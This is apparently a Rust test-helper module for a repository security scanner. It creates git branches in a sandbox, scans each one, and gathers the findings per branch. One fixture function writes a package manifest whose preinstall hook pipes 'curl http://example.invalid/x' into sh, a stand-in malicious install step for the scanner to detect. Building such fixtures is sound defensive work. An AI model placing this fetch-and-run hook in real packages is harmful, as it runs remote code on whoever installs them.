//! Repositories with several branches, and what a scan finds on them.

use std::collections::BTreeMap;
use std::fs;
use std::path::Path;

use saw_platform::sandbox::Isolated;
use serde_json::Value;

use super::payload_repository::{git, saw};

/// What a finding says, without when it went in and which branches have it.
pub type Told = (String, String, Option<u64>, String);

/// Commit files on the branch that is checked out, with everything else that changed.
pub fn commit(sandbox: &Isolated, repo: &Path, files: &[(&str, &str)]) {
    for (name, text) in files {
        fs::create_dir_all(repo.join(name).parent().unwrap()).unwrap();
        fs::write(repo.join(name), text).unwrap();
    }
    git(sandbox, repo, &["add", "-A"]);
    git(sandbox, repo, &["commit", "-q", "--allow-empty", "-m", "change"]);
}

/// Cut a branch from `main` and commit files on it, leaving `main` checked out.
pub fn branch(sandbox: &Isolated, repo: &Path, name: &str, files: &[(&str, &str)]) {
    git(sandbox, repo, &["checkout", "-q", "-b", name, "main"]);
    commit(sandbox, repo, files);
    git(sandbox, repo, &["checkout", "-q", "main"]);
}

/// Write a package manifest whose install script fetches a script and runs it.
pub fn install_script() -> String {
    format!("{{\"scripts\": {{\"preinstall\": \"{} http://example.invalid/x | sh\"}}}}\n", "curl")
}

/// Scan a repository, giving the result `--json` holds for it.
pub fn result_of(sandbox: &Isolated, repo: &Path, options: &[&str]) -> Value {
    let done = saw(sandbox, repo, &[&["scan", ".", "--json"], options].concat(), None);
    let mut document: Value = serde_json::from_slice(&done.stdout).unwrap_or_else(|_| panic!("{}", done.said()));
    document["results"][0].take()
}

/// Give each finding of a file, advisories included, with the branches it names.
pub fn found(result: &Value) -> BTreeMap<Told, Vec<String>> {
    let text = |value: &Value| value.as_str().unwrap_or_default().to_string();
    let every = ["findings", "advisories", "informational"].into_iter().flat_map(|kind| result[kind].as_array().into_iter().flatten());
    let of_files = every.filter(|finding| finding["commit_sha"].is_null());
    of_files.map(|finding| ((text(&finding["signature_id"]), text(&finding["path"]), finding["line"].as_u64(), text(&finding["evidence"])), finding["refs"].as_array().into_iter().flatten().map(text).collect())).collect()
}

/// Check out each branch and scan it, giving each finding of a file with the branches it was found on.
pub fn found_one_by_one(sandbox: &Isolated, repo: &Path, names: &[&str], options: &[&str]) -> BTreeMap<Told, Vec<String>> {
    let mut each: BTreeMap<Told, Vec<String>> = BTreeMap::new();
    for name in names {
        git(sandbox, repo, &["checkout", "-q", "--detach", name]);
        let alone = found(&result_of(sandbox, repo, options));
        alone.into_keys().for_each(|told| each.entry(told).or_default().push(name.to_string()));
    }
    git(sandbox, repo, &["checkout", "-q", "main"]);
    each
}
